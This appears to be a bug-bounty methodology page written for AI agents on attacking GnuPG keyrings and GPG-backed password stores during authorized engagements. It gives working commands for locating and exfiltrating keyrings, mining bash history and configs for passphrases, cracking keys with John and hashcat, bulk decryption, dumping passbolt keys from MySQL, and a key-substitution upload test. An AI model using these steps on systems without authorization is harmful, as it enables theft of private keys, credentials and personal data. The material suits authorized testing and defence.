---
technology: GnuPG (OpenPGP)
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: credential-stores
evidence: "9 writeups (see ../internal coverage ledger)"
provenance: "corpus-mined from 9 strict-gated writeups in the writeup corpus + upstream-verified: openwall/john gpg format + gpg2john (OpenPGP/GnuPG Secret Key, s2k-count cost), hashcat $gpg$ modes (17010 S2K secret-key form; 16700-family symmetric OpenPGP), RFC 4880 OpenPGP packet structure (tags 5/7, S2K types 0/1/3, usage byte 254/255, GNU-dummy 101), GnuPG --pinentry-mode=loopback. Accessed 2026-11-12; enrichment 2026-12-02 verified against NVD/GHSA advisories (CVE-2026-24881, CVE-2026-24882, CVE-2026-41989, CVE-2026-41990, CVE-2022-34903), RFC 9580 Argon2 S2K, GnuPG --s2k-calibration docs, hashcat modes 17010/17020/17030, passbolt advisories (CVE-2024-33669, CVE-2025-27913)"
last-refresh: 2026-12-02
---

Companion page: [[gpg|GnuPG overview]] — the keyring-as-secret-store model and where key material lives. Sibling stores: [[keepass]] (KDBX containers) and [[windows-secrets]] (DPAPI/LSA/registry stores) — same lifecycle, different containers. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# GnuPG Bug Bounty Methodology

**Scope:** GPG as a loot object and decryption target — locating keyrings, keys, and ciphertexts; offline passphrase cracking; non-interactive decryption; GPG-backed credential stores (passpie, passbolt, pass); PGP-mandating application workflows. **Out of scope:** signing-infrastructure attacks (keyserver poisoning, web-of-trust), cryptographic breaks of OpenPGP itself, and the cracking tools' internals (tools vault).

**Authorization:** presume written permission. Keyrings and decrypted dumps are strictly need-to-know loot; cracked passphrases are credentials of real people — handle per engagement rules. Every technique below is single-action, low-volume, and evidence-oriented.

---

### Where the money is (triage priority)

| Priority | Class | Typical GPG shape | Typical severity |
|---|---|---|---|
| 1 | Unprotected secret key (no passphrase) | S2K usage byte 0; `gpg --import` + decrypt immediately | Critical |
| 2 | Passphrase reuse from same-host credentials | DB connection strings, `.bash_history`, app configs share the passphrase | Critical |
| 3 | World-readable keyring / key file | `~/.gnupg` or `private-keys-v1.d/` with o+r permissions; any user can exfiltrate | High–Critical |
| 4 | Key material in application databases | passbolt stores armored private keys in MySQL; dump the table, crack the passphrase | High |
| 5 | Armored keys in repos / tickets / chat | `BEGIN PGP PRIVATE KEY BLOCK` in git history, wiki, ticketing system | High |
| 6 | Weak S2K parameters | Low iteration count, Simple (type 0) or Salted (type 1) S2K instead of Iterated-and-Salted (type 3) | Medium–High |
| 7 | Symmetric encryption with dictionary passphrase | `gpg --symmetric` ciphertexts cracked via hashcat 16700-family | Medium–High |
| 8 | Application-level PGP verification bugs | Signature bypass: unsigned input still processed, return-code not checked | High |
| 9 | GnuPG / libgcrypt version vulnerabilities | CVE-2026-24881 (KEM overflow), CVE-2026-41989 (libgcrypt ECDH heap overflow) | Varies |
| 10 | Credential stores (passpie, pass) with reused passphrases | Structured theft — full username/password/URL rows from one crack | High |

Phases 1–2 build the target map; Phases 3–5 are where most payouts come from; Phases 6–8 round out coverage. Work them in order on a fresh target.

### Noise and scope discipline

GPG methodology is inherently low-noise — most work is offline after exfiltration — but two traps apply:

- **Do not crack on the target.** Exfiltrate hash material and crack offline. Running John or hashcat on a compromised host is loud, slow, and unnecessary.
- **Do not bulk-decrypt on the target.** Import the keyring and decrypt on your own machine. The only exception: a CTF or lab where the flag requires on-host decryption.
- **Handle decrypted loot per engagement rules.** Decrypted database dumps contain real credentials, PII, and business data. Exfiltrate only what the engagement scope allows; note what you *could* have taken.
- **Do not enumerate keyrings at high speed.** The `find` commands in Phase 1 are single-pass, file-system-only operations — they should not be repeated or parallelized on live production hosts.
- **Passphrase-reuse hunting is bounded.** Check application configs, history files, and credential stores on the same host. Do not spray the passphrase across other hosts or services unless the engagement rules explicitly permit lateral movement.

---

## Decision tree (one screen)

1. `~/.gnupg` or `.asc`/key file found → Phase 2 (triage) → Phase 4 (crack) or direct import if unprotected.
2. `*.gpg`/`.tar.gz.enc` ciphertext found, no key on host → Phase 1b (key hunt) — app configs for the passphrase first, other hosts' keyrings second.
3. Credential-manager artifacts (passpie `.keys`, passbolt DB, `pass` store) → Phase 6.
4. Web app demanding GPG signatures / offering PGP verification → Phase 7.
5. Key + passphrase in hand → Phase 5 (decrypt everything pairing to that key).

---

## Phase 1 — Locating the three piles

Goal: find every GPG-related artifact on the host — keyrings, key files, and ciphertexts — and record their permissions before anything else.

### 1.1 Keyrings and key directories

```bash
# modern GnuPG keyrings (private-keys-v1.d is the target)
ls -la /home/*/.gnupg/ 2>/dev/null
find / -type d -name ".gnupg" 2>/dev/null
# -> /home/admin/.gnupg/   (drwx------ = owner-only: expected)
# -> /home/deploy/.gnupg/  (drwxr-xr-x = world-readable: finding)

# check permissions on the actual secret-key files
ls -la /home/*/.gnupg/private-keys-v1.d/ 2>/dev/null
# -> -rw------- = owner-only: expected
# -> -rw-r--r-- = world-readable: Critical finding — any user steals the key
```

**Decision point:** if `~/.gnupg` or `private-keys-v1.d/` is world-readable, the secret keys are exfiltratable by the current user regardless of the home directory's permissions. Record the `ls -la` output as evidence *before* touching anything — the permission state is the finding.

GnuPG enforces `700` on `~/.gnupg` by default and prints `WARNING: unsafe permissions on homedir` when it detects looser modes. A world-readable keyring directory means someone (a deployment script, a container build, a manual chmod) deliberately or accidentally weakened the default.

### 1.2 Key files and ciphertexts

```bash
# key files and ciphertexts (extensions are unreliable — cast a wide net)
find / \( -name "*.asc" -o -name "*.gpg" -o -name "*.pgp" -o -name "*.keys" -o -name "*.tar.gz.enc" -o -name "*.enc" \) 2>/dev/null | grep -vE "node_modules|/proc"
# -> /var/backups/db-2026-11-01.sql.gpg      (ciphertext — Phase 2 pairing)
# -> /home/admin/.gnupg/openpgp-revocs.d/    (revocation certs — low value)
# -> /srv/passpie/.keys                       (passpie GPG key — Phase 6)

# armored keys hiding inside data (dumps, tickets, notes, wiki exports)
grep -rl "BEGIN PGP PRIVATE KEY BLOCK" /home /var /srv /opt /tmp 2>/dev/null
# -> /opt/app/config/signing.key             (armored private key in app config)
# -> /var/lib/mysql-backup/users.sql          (private key stored in a DB dump)
```

### 1.3 Typical habitats

```bash
# backup directories — the highest-yield single location
ls -la /var/backups/ /home/*/backups/ /srv/backup* 2>/dev/null

# application config directories (passphrase reuse candidates)
grep -rli "gpg\|passphrase\|encrypt" /etc/ /opt/*/config/ /srv/*/config/ 2>/dev/null

# bash history (passphrases in command lines)
cat /home/*/.bash_history 2>/dev/null | grep -i "gpg\|passphrase\|decrypt"
# -> gpg --passphrase 'Summer2026!' -d backup.sql.gpg   (passphrase in cleartext)

# git repos (committed keys and secrets)
find /home /srv /opt -name ".git" -type d 2>/dev/null
# for each repo: git log --all --diff-filter=A -- '*.asc' '*.gpg' '*.keys'
```

Record permissions as you go: a world-readable `.gnupg` (or world-readable `private-keys-v1.d`) means every secret-key file inside is exfiltratable by the current user, whatever the home directory's intent was.

### 1.4 Container, cloud, and CI habitats

GPG keys appear in deployment contexts that bypass the standard keyring:

- **Docker images:** `COPY` or `ADD` of `.asc` files in Dockerfiles; keys baked into layers survive `docker history --no-trunc`. Check `docker inspect` and layer extraction.
- **CI/CD secrets:** GPG keys stored as pipeline variables (GitLab CI, GitHub Actions secrets) are injected as environment variables or files at build time — leaked in build logs, debug output, or artifact caches.
- **Cloud metadata and secrets managers:** keys stored in AWS Secrets Manager, Vault, or SSM Parameter Store are retrieved at runtime — the retrieval script or the environment variable it populates is the passphrase-reuse candidate.
- **Kubernetes secrets:** GPG keys in `Secret` objects are base64-encoded, not encrypted — `kubectl get secret -o yaml` from any namespace-scoped RBAC role exposes them.

**Evidence to capture at Phase 1 close:** a table of every GPG artifact, its path, permissions, type (keyring / key file / ciphertext / store), and which key ID it relates to (from Phase 2). This table is the input to every subsequent phase.

---

## Phase 2 — Triage: what pairs with what

Goal: classify every artifact from Phase 1 — secret key vs. public-only, protected vs. unprotected, which ciphertext needs which key — and determine the fastest path to decryption.

### 2.1 File identification

```bash
file loot.gpg loot.asc
# -> loot.gpg: PGP RSA encrypted session key ...    (ciphertext — needs a secret key)
# -> loot.asc: PGP private key block                 (secret key — crack or import)
# -> stale.gpg: GPG symmetrically encrypted data     (symmetric — passphrase-only, no key needed)
```

**Decision point:** symmetric ciphertexts (`GPG symmetrically encrypted data`) skip the entire key-hunting workflow — they go straight to Phase 4 passphrase cracking with hashcat 16700-family modes. Asymmetric ciphertexts need their matching secret key.

### 2.2 Packet-level inspection

```bash
gpg --list-packets ciphertext.gpg 2>&1 | head
# -> :pubkey enc packet: version 3, algo 1, keyid ABCDEF1234567890
#    (this is the key ID that would decrypt — search your Phase 1 loot for it)

gpg --show-keys suspect.asc
# -> sec   rsa4096/0xABCDEF1234567890 2024-01-15 [SC]
#         Key fingerprint = AAAA BBBB CCCC DDDD ...
# -> uid   Admin User <admin@example.com>
#    (sec = secret key present; pub = public only — stop, this won't decrypt anything)
```

`--show-keys` is the non-importing read: it shows the key's capabilities (Sign, Certify, Encrypt, Authenticate) and whether the secret part is present (`sec` vs. `pub`), without adding it to your keyring. Use it before importing anything.

### 2.3 S2K parameter assessment

The S2K parameters on the secret key determine how expensive cracking will be:

```bash
gpg --list-packets --verbose secret.asc 2>&1 | grep -A5 "iter+salt"
# -> iter+salt S2K, algo: 7, SHA1 protection, hash: 2, salt: ...
#    count: 65011712 (255)
#    (count 65011712 = maximum RFC 4880 single-byte encoding — expect ~100ms per guess on modern hardware)

# S2K type tells you the protection quality:
# Type 0 (Simple S2K): hash(passphrase) — no salt, no iteration; trivially fast to crack
# Type 1 (Salted S2K): hash(salt + passphrase) — salted but not iterated; fast
# Type 3 (Iterated-and-Salted): hash(iterated(salt + passphrase)) — standard modern protection
# Type 4 (Argon2, RFC 9580 / v6 keys): memory-hard KDF — dramatically harder to crack
```

**Decision points:**
- **S2K usage byte 0** (no protection): the key has no passphrase at all — skip to Phase 5 and import directly.
- **S2K type 0 or 1**: extremely fast to crack; prioritize this key.
- **S2K type 3 with low count** (< 1M iterations): faster than modern defaults; a good candidate.
- **S2K type 3 with high count** (≥ 65M): standard modern protection; dictionary attack is the only practical path.
- **S2K type 4 (Argon2)**: RFC 9580 / GnuPG v6 key format; memory-hard derivation makes GPU cracking impractical with current tooling. Report the finding but note the cracking limitation.
- **GNU-dummy (S2K type 101)**: no secret material present — this is a stub, not a crackable artifact. Stop.

Modern GnuPG (2.2+) auto-calibrates the S2K iteration count to target ~100ms per derivation on the generating machine. The count can be inspected: `gpg-connect-agent 'GETINFO s2k_count_cal' /bye` on a machine running gpg-agent returns the calibrated value. Keys generated on fast hardware will have higher counts; keys generated on slow hardware (embedded, CI runners) may have surprisingly low counts.

### 2.4 Build the pairing map

Build the pairing map: which ciphertext names which key ID; which key file holds which key ID; which pile is missing. An encrypted dump whose key ID matches no keyring you hold routes to Phase 1b (hunting that key ID across hosts, databases, and backups) — not to cracking what you already have.

| Artifact | Type | Key ID | S2K | Pairs with | Next step |
|---|---|---|---|---|---|
| `/var/backups/db.sql.gpg` | Ciphertext (asymmetric) | `0xABCD...` | — | `admin.asc` | Phase 4 → 5 |
| `/home/admin/.gnupg/private-keys-v1.d/ABC...key` | Secret key | `0xABCD...` | Type 3, count 65M | `db.sql.gpg` | Phase 4 |
| `/srv/backup/archive.tar.gpg` | Ciphertext (symmetric) | — | — | passphrase only | Phase 4 (hashcat 16700) |
| `/opt/app/signing.asc` | Secret key | `0x1234...` | Usage byte 0 | unknown | Phase 5 (no crack needed) |

**Evidence to capture:** the pairing map itself, with `--list-packets` and `--show-keys` output for each artifact.

---

## Phase 3 — Exfiltration

Goal: get the key material and ciphertexts off the target and onto your cracking workstation, with the minimum footprint.

### 3.1 Full keyring exfiltration

```bash
tar czf /tmp/gnupg.tgz /home/victim/.gnupg            # whole keyring: private-keys-v1.d + pubring + trustdb
# -> includes private-keys-v1.d/*.key (the actual secret-key files),
#    pubring.kbx, trustdb.gpg, and gpg-agent.conf

# or single files; armored keys copy as text
base64 -w0 key.asc > exfil.txt
```

Take the entire `~/.gnupg`, not just `secring`-shaped files — modern GnuPG stores each secret key as its own file in `private-keys-v1.d/` and gpg2john wants exactly those (or the armored equivalent). `random_seed` and revocation certificates are low value; skip them when stealth matters.

### 3.2 Minimal exfiltration (stealth)

When the full keyring is too large or too noisy:

```bash
# copy only the secret-key files and the target ciphertexts
cp /home/victim/.gnupg/private-keys-v1.d/*.key /tmp/exfil/
# or export armored from an already-imported keyring (if gpg is available as the user)
gpg --export-secret-keys --armor 0xABCDEF1234567890 > /tmp/secret.asc
```

**Decision point:** if you have shell access as the key owner and gpg-agent is running, you may be able to decrypt directly on the host (Phase 5) without cracking at all — gpg-agent caches the passphrase for a configurable `default-cache-ttl` (default 600 seconds). Try `gpg --batch -d ciphertext.gpg` before investing in exfiltration. If the agent returns the plaintext without prompting, record the decrypted output and note the agent-cache finding.

### 3.3 Legacy keyring formats

Legacy GnuPG 1.x keyrings (`secring.gpg`/`pubring.gpg`) are a single binary file per ring. They are directly consumable by gpg2john and by other OpenPGP implementations (netpgp on the BSDs reads a stolen `~/.gnupg` directly). A stale keyring on an abandoned account is still a live secret store — do not skip it because the GnuPG version looks old.

---

## Phase 4 — Offline passphrase cracking

Goal: recover the passphrase for each protected secret key, working from cheapest to most expensive attack.

**Precondition:** you have the secret key (from Phase 3) on your cracking workstation, and Phase 2 confirmed the key is passphrase-protected (S2K usage byte 254 or 255, not 0).

### 4.1 Hash extraction

```bash
gpg2john armored_key.asc > key.hash
# -> armored_key.asc:$gpg$*17*...  (the $gpg$ hash with S2K parameters embedded)

# for binary private-keys-v1.d files:
gpg2john /path/to/private-keys-v1.d/ABCDEF1234567890.key > key.hash

# sanity checks:
# 1. Does the key even have a passphrase? usage byte 0 = unprotected → skip to Phase 5
# 2. Is this a GNU-dummy stub? gpg2john will warn or produce no output → stop, nothing to crack
# 3. John reports the cost:
john key.hash --list=format-tests 2>&1 | grep -i "s2k\|cost"
# -> cost: s2k-count 65011712   (high — budget your wordlist accordingly)
```

If john reports the hash loaded with **no** secret material or the key parses as a stub (GNU-dummy, S2K type 101), the private key is absent by design — stop, this is not a crackable artifact.

### 4.2 Attack ordering

The S2K work factor makes guesses expensive — spend them well. Order of attack:

1. **Reused credentials from the same host** — database connection strings in app source, `.bash_history`, other config files, environment variables, Kubernetes secrets. File-encryption passphrases are reused at high rates; this is the fastest real-world win.

```bash
# mine the host for passphrase candidates before any brute force
grep -rh "password\|passphrase\|secret\|key" /home/victim/.bash_history \
  /opt/app/.env /etc/app/config.yml 2>/dev/null | sort -u > candidates.txt
john key.hash --wordlist=candidates.txt --format=gpg
# -> one guess at the S2K cost is cheap when the passphrase is on the same host
```

2. **Organization-targeted wordlists** (hostnames, project names, years, common patterns) with best64-style rules.

```bash
john key.hash --wordlist=org_custom.txt --rules=best64 --format=gpg
```

3. **Raw rockyou** — background it; john reports the cost (`s2k-count`) per hash, so estimate before promising.

```bash
john key.hash --wordlist=/usr/share/wordlists/rockyou.txt --format=gpg
```

### 4.3 Hashcat path

```bash
# hashcat mode selection by hash algorithm:
# 17010 = GPG (AES-128/AES-256 + SHA-1) — the most common form
# 17020 = GPG (AES-128/AES-256 + SHA-512)
# 17030 = GPG (AES-128/AES-256 + SHA-256)
# 16700-family = symmetric-only OpenPGP (gpg --symmetric ciphertexts)

hashcat -m 17010 key.hash /usr/share/wordlists/rockyou.txt
# -> if hashcat rejects the hash: gpg2john output may need minor reformatting
#    (john's format includes the filename prefix; strip to the $gpg$... portion)
```

**Note:** gpg2john's `$gpg$` output is designed for John; hashcat's parser is stricter. If hashcat rejects the hash with a token-length exception, extract just the `$gpg$*...*` portion without the filename prefix. For stubborn hashes, use John directly — it handles all gpg2john output natively.

### 4.4 Argon2 / RFC 9580 keys

GnuPG 2.5+ can generate v6 keys (RFC 9580) protected by Argon2 S2K (type 4) instead of iterated-and-salted S2K (type 3). Argon2 is a memory-hard KDF: GPU-based cracking is dramatically slower than for type 3 hashes, and as of late 2026, John and hashcat support for Argon2-protected OpenPGP keys is limited.

**Decision point:** if Phase 2 shows S2K type 4 (Argon2), passphrase reuse from same-host credentials (attack order #1) is the only practical path. Report the key as found and the S2K parameters; do not promise a dictionary attack on Argon2-protected material without confirming tool support and estimating cost.

### 4.5 Cost estimation and decision points

Before committing to a long crack:

```bash
# john shows the cost per hash
john key.hash --format=gpg --test=1
# -> Speed: 42 guesses/sec   (at s2k-count 65011712 — rockyou's 14M lines ≈ 92 hours)
```

**Decision framework:**
- **< 1 hour with candidates.txt:** always worth running.
- **1–24 hours with rockyou + rules:** run it, report preliminary findings from other phases while it runs.
- **> 24 hours:** evaluate whether the ciphertext's contents justify the compute. A database dump is worth days; a single flag file may not be.
- **Uncracked after exhausting candidates:** note the attempt, the S2K parameters, and the wordlists used. The honest report is "protected by S2K type 3 at count N; resistant to dictionary attack with [wordlists]" — not "uncrackable."

**Evidence to capture:** the cracked passphrase (redacted in reports), the hash file, John/hashcat output showing the crack, and the S2K parameters. If the crack fails, capture the attempt log to prove the effort.

---

## Phase 5 — Non-interactive decryption

Goal: decrypt every ciphertext that the pairing map tied to a recovered key, and extract the loot.

**Precondition:** you have the secret key imported (or the passphrase for symmetric ciphertexts) from Phase 4.

### 5.1 Import and decrypt

```bash
gpg --import recovered.key                                  # or import the whole keyring tarball
# -> gpg: key 0xABCDEF1234567890: secret key imported

gpg --list-secret-keys                                      # confirm arrival + key ID
# -> sec   rsa4096/0xABCDEF1234567890 2024-01-15 [SC]

gpg --batch --yes --pinentry-mode=loopback --passphrase 'RECOVERED_PW' -d backup.sql.gpg > backup.sql
# -> gpg: encrypted with rsa4096 key, ID 0xABCDEF1234567890
#    (file decrypts; backup.sql now contains the plaintext)
```

Loopback mode is mandatory for shells and scripts — interactive pinentry fails or hangs in non-TTY contexts. The `--batch --yes` flags suppress interactive prompts; `--pinentry-mode=loopback` tells gpg-agent to accept the passphrase from the command line instead of launching a GUI dialog.

### 5.2 Batch processing

Batch-decrypt every ciphertext the pairing map tied to the key:

```bash
# decrypt all matching ciphertexts in a directory
for f in /path/to/loot/*.gpg; do
  gpg --batch --yes --pinentry-mode=loopback \
    --passphrase 'RECOVERED_PW' -d "$f" > "${f%.gpg}" 2>>decrypt.log
done
```

Classify decrypted output by type:
- **Database dumps** (`*.sql.gpg` → SQL) — mine for credentials, PII, and further lateral-move material. Decrypted database dumps feed the credential-reuse loops of every other unit.
- **Encrypted tars** (`*.tar.gz.gpg`) — decompress after decrypt (`tar xzf`); check for nested encrypted files.
- **Single files** — flag/secret files, configuration backups, certificate bundles.
- **Symmetric ciphertexts** — same workflow but no key import needed:

```bash
gpg --batch --yes --pinentry-mode=loopback --passphrase 'RECOVERED_PW' -d symmetric.gpg > plaintext
```

### 5.3 Evidence capture

For every successful decryption:
1. Record the command and its output (the gpg status line naming the key ID and algorithm).
2. Record the first few lines of the decrypted content to prove the decryption worked — not the full dump.
3. Hash the decrypted file (`sha256sum`) for chain-of-custody.
4. Note what the decrypted material contains at a category level (credentials, PII, business data) without quoting sensitive content in the report.

---

## Phase 6 — GPG-backed credential stores

Goal: when the GPG key protects a structured credential store, extract and decrypt the entire store for maximum lateral value.

### 6.1 passpie

passpie is a directory of one `.gpg`-encrypted YAML file per credential plus a `.keys` file containing the GPG key(s). The whole store is two file types: exfiltrate both, crack the `.keys` passphrase (Phase 4), then decrypt each entry for structured username/password/URL rows — the same loot shape as a [[keepass]] database.

```bash
# locate the store
find / -name ".passpie" -type d 2>/dev/null
ls -la /home/victim/.passpie/
# -> .keys           (GPG key file — this is the Phase 4 target)
# -> credential1.gpg (encrypted YAML: login, password, url, notes)
# -> credential2.gpg

# exfiltrate
tar czf /tmp/passpie.tgz /home/victim/.passpie/

# on your workstation: crack the .keys passphrase
gpg2john /path/to/exfil/.passpie/.keys > passpie.hash
john passpie.hash --wordlist=candidates.txt --format=gpg

# then export all credentials (if passpie is installed)
PASSPIE_DATABASE=/path/to/exfil/.passpie passpie export passwords.txt
# -> login: admin@example.com  password: ...  url: https://example.com

# or decrypt each entry with gpg directly
gpg --batch --yes --pinentry-mode=loopback --passphrase 'CRACKED_PW' \
  --homedir /path/to/exfil/.passpie -d credential1.gpg
```

### 6.2 passbolt

passbolt is a server-side password manager whose MySQL schema stores each user's **armored private GPG key** (and its passphrase) in the database. With database read access, dump the users/key tables, de-armor the key (or feed the stored blob to gpg2john directly — armor is just base64 wrapping), crack or take the stored passphrase, then decrypt the secrets table entries client-side equivalent.

```bash
# with MySQL access: dump the GPG keys
mysql -u root -p passbolt -e "SELECT id, username, armored_key FROM gpgkeys;" > gpgkeys.dump
# -> each row contains a full armored private key block

# extract and crack each key
# (the armored key is in the armored_key column — save to .asc files)
gpg2john user1.asc > user1.hash
john user1.hash --wordlist=candidates.txt --format=gpg

# then decrypt the user's secrets
mysql -u root -p passbolt -e "SELECT s.name, s.data FROM secrets s JOIN users u ON s.user_id = u.id WHERE u.username = 'admin@example.com';"
# -> each secret's data field is PGP-encrypted to the user's key
gpg --batch --yes --pinentry-mode=loopback --passphrase 'CRACKED_PW' -d secret_data.gpg
```

**Passbolt-specific CVEs to note:**
- CVE-2024-33669 — browser extension leaked password characters to HaveIBeenPwned during typing (fixed in extension 4.6.2).
- CVE-2025-27913 — host header injection in the API (fixed in 4.11.1+/v5).

### 6.3 pass (password-store)

`pass` (password-store) encrypts each credential as a separate `.gpg` file under `~/.password-store/`, using the GPG key ID listed in `.gpg-id`. The structure is a directory tree where path = category and filename = credential name:

```bash
find /home/*/.password-store/ -name "*.gpg" 2>/dev/null
# -> /home/victim/.password-store/email/admin.gpg
# -> /home/victim/.password-store/servers/prod-db.gpg

cat /home/victim/.password-store/.gpg-id
# -> 0xABCDEF1234567890   (the key ID protecting the store — match to Phase 2)

# with the key and passphrase:
gpg --batch --yes --pinentry-mode=loopback --passphrase 'CRACKED_PW' \
  -d /path/to/exfil/.password-store/servers/prod-db.gpg
# -> first line: the password; subsequent lines: metadata (username, URL, notes)
```

---

## Phase 7 — PGP-mandating application workflows

Goal: when the application itself speaks PGP — verification services, encrypted-message portals, upload flows requiring detached signatures — attack the application's handling, not GnuPG's cryptography.

### 7.1 Workflow enumeration

Enumerate the workflow as the user experiences it: keypair generation, public-key upload (`gpg --gen-key`, `gpg --export -a "name" > public.asc`), detached signing (`gpg -u name --detach-sign file`), message encrypt/verify endpoints.

Attack surface is the app's handling, not GnuPG's crypto: signature-verification bugs (accepting unsigned/modified input, verification-result confusion — check whether a failed verify still processes the payload), template injection through message content, and trust placed in uploaded keys.

The keypair you generate for the workflow is your own tooling — but the app's *stored* keys and passphrases (server configs, databases) are Phase 1 loot like any other.

### 7.2 Signature verification bugs

The most common application-level PGP flaw: the app calls `gpg --verify` and checks the exit code, but processes the payload regardless of the result — or checks stdout instead of the exit code, which is spoofable via notation injection (CVE-2022-34903).

```python
# VULNERABLE — processes the payload before checking verification
import subprocess

def verify_and_process(signed_file):
    result = subprocess.run(["gpg", "--verify", signed_file], capture_output=True)
    process_payload(signed_file)         # happens even if verify failed
    if result.returncode != 0:
        log.warning("Signature invalid")  # warning, not a gate
    return True

# SECURE — verification gates processing; exit code is the authority
import subprocess

def verify_and_process(signed_file):
    result = subprocess.run(
        ["gpg", "--verify", "--status-fd", "2", signed_file],
        capture_output=True
    )
    if result.returncode != 0:
        raise ValueError("Signature verification failed")
    if b"GOODSIG" not in result.stderr:
        raise ValueError("No valid signature found")
    process_payload(signed_file)
    return True
```

```bash
# test: submit unsigned or tampered input and observe whether the app processes it
# 1. create valid signed file
echo "legitimate payload" | gpg --clearsign > signed.txt
# 2. modify the payload after signing
sed -i 's/legitimate/tampered/' signed.txt
# 3. submit — if the app accepts and processes the tampered content, that's the finding
curl -s https://api.example.com/verify-upload -F "file=@signed.txt"
```

### 7.3 Key upload and trust abuse

When the app accepts user-uploaded public keys for encryption or verification:

- **Key substitution:** upload your own public key claiming to be another user; if the app encrypts data to that key, you decrypt it with your private key.
- **Malformed key packets:** submit a crafted key with oversized subpackets, unusual algorithm IDs, or embedded notation data — observe whether the app crashes, leaks stack traces, or behaves unexpectedly.
- **Key ID collision:** if the app matches keys by short (32-bit) key ID rather than full fingerprint, craft a key with a colliding short ID.

```bash
# test key substitution: does the app accept a key for a different email?
gpg --gen-key   # generate a key with the victim's email but your own passphrase
gpg --export --armor "victim@example.com" > fake_key.asc
curl -s https://api.example.com/upload-key -F "key=@fake_key.asc"
# -> if accepted: request encrypted data; decrypt with your private key
```

### 7.4 Passphrase handling in automation

```bash
# VULNERABLE — passphrase visible in process list and shell history
gpg --passphrase 'MySecret123' -d backup.sql.gpg > backup.sql
# -> ps aux shows the passphrase; .bash_history records it permanently

# SECURE — passphrase from file descriptor, not command line
gpg --batch --yes --pinentry-mode=loopback --passphrase-fd 3 \
  -d backup.sql.gpg > backup.sql 3< <(cat /run/secrets/gpg_passphrase)
# -> passphrase never appears in ps output or shell history
```

When you find passphrases in `.bash_history`, process listings, or environment variables, that is a finding independent of whether the key itself is crackable.

---

## Phase 8 — Version-gated vulnerabilities

Goal: check whether the target's GnuPG, libgcrypt, or related component versions are affected by known CVEs that change the engagement's outcome.

### 8.1 Version fingerprinting

```bash
gpg --version
# -> gpg (GnuPG) 2.4.3
#    libgcrypt 1.10.2
#    (both version and libgcrypt version are shown)

gpg --version 2>&1 | head -3
# -> also shows the compilation options and supported algorithms
```

If you don't have shell access, indirect signals: the S2K parameters and key format versions from Phase 2 (v4 keys = RFC 4880; v6 keys = RFC 9580 / GnuPG 2.5+), and application behavior when fed malformed input.

### 8.2 CVE quick table (verified)

| Component | CVE | Problem | Fixed |
|---|---|---|---|
| GnuPG 2.5.13–2.5.16 | CVE-2026-24881 | Stack buffer overflow in gpg-agent KEM PKDECRYPT — a crafted CMS EnvelopedData message with an oversized wrapped session key overflows a 256-byte stack buffer before integrity checks complete; DoS crash, potential RCE | 2.5.17 |
| GnuPG 2.5.13–2.5.16 | CVE-2026-24882 | Stack buffer overflow in TPM2 PKDECRYPT handler; related to T8044 | 2.5.17 |
| libgcrypt < 1.10.4 / 1.11.0–1.11.2 / 1.12.0–1.12.1 | CVE-2026-41989 | Heap overflow in ECDH `gcry_pk_decrypt` — out-of-bounds write; DoS / crash | 1.10.4, 1.11.3, 1.12.2 |
| libgcrypt < 1.12.2 | CVE-2026-41990 | Missing bounds check in Dilithium signing (static array writes); limited exploitability | 1.12.2 |
| GnuPG < 2.4.1 | CVE-2022-34903 | Signature status-line injection via long notation name — spoofs `GOODSIG` output; exploitable when callers parse gpg's status output | 2.4.1 |
| passbolt extension < 4.6.2 | CVE-2024-33669 | Browser extension leaked password characters to HaveIBeenPwned API during typing | 4.6.2 |
| passbolt API ≤ 4.11.1 | CVE-2025-27913 | Host header injection in the API | 4.11.1 / v5 |

**How to use this table:** CVE-2026-24881 requires the target to run GnuPG 2.5.x (the development branch) and handle CMS/S/MIME — narrow scope, but Critical when it applies. CVE-2022-34903 is the broader-impact row: any application that parses gpg's `--status-fd` output on GnuPG < 2.4.1 is vulnerable to signature spoofing — check the application's verification code path (Phase 7.2). The libgcrypt rows affect any operation using the affected crypto primitive on the vulnerable versions.

---

## Reporting

Structure every finding the same way:

1. **Title — impact first.** "World-readable `~/.gnupg` exposes secret key for database-backup decryption" beats "GPG directory permissions."
2. **Preconditions.** Shell access level, user context, what was readable.
3. **Steps / PoC.** Copy-pasteable commands: the `ls -la` or `find` that found the artifact, the gpg2john extraction, the crack, the decryption.
4. **Evidence.** The permission output, the hash file (not the passphrase in cleartext), the first lines of decrypted output proving success. Never exfiltrate more data than the proof needs.
5. **Remediation.** GPG-specific: `chmod 700 ~/.gnupg`, `chmod 600 private-keys-v1.d/*`, use gpg-agent with appropriate `default-cache-ttl`, rotate the compromised key, re-encrypt affected data, audit passphrase reuse.

Severity rules of thumb: unprotected secret key with matching ciphertext containing credentials — Critical; world-readable keyring — High to Critical depending on what it decrypts; passphrase cracked from reused credential — High; weak S2K parameters — Medium (finding alone) to High (when combined with successful crack); application verification bypass — High; information disclosure of key metadata — Low/Info.

---

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to disprove. A claim you attacked hard and could not break is evidence; a checklist you ticked is not.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A non-owner user can read secret-key material | `~/.gnupg` and `private-keys-v1.d/` are `700`/`600` respectively; no world-readable key files found |
| A secret key has no passphrase protection | every key's S2K usage byte is 254 or 255 (protected), never 0 |
| The passphrase is reused from same-host credentials | no match found between key passphrase and application configs, history, environment variables |
| A GPG-encrypted backup can be decrypted with a dictionary attack | passphrase resists targeted wordlists + rockyou at the key's S2K cost |
| Armored private keys exist outside `~/.gnupg` | `grep -rl "BEGIN PGP PRIVATE KEY BLOCK"` across data directories returns no results |
| Application PGP verification is bypassable | unsigned/tampered payloads are rejected; exit code and `GOODSIG` are both checked |
| The GnuPG version is vulnerable to known CVEs | `gpg --version` shows a version above every row in the 8.2 table |
| Credential-store passphrases are distinct from key passphrases | passpie/pass/passbolt passphrases do not match the GPG key passphrase |

The one claim you can rarely close from outside: whether the passphrase is strong enough to resist a well-resourced attacker with custom hardware. Report the S2K parameters and your cracking effort honestly — "resisted N hours of [method] on [hardware]" — and let the client assess their own threat model.

---

## Appendix A — Tool map (tools vault owns per-tool detail)

- **gpg2john** — OpenPGP secret-key to `$gpg$` hash extraction (armored, binary, keyring files). Parses secret-key packets (tags 5/7), skips GNU-dummy stubs (S2K type 101), and emits hashes with S2K parameters. Outputs are natively consumed by John; hashcat may need the filename prefix stripped.
- **John the Ripper** — `--format=gpg`, reports `s2k-count` cost; wordlist + rules workflow. `--test=1` gives speed estimates per hash for cost planning.
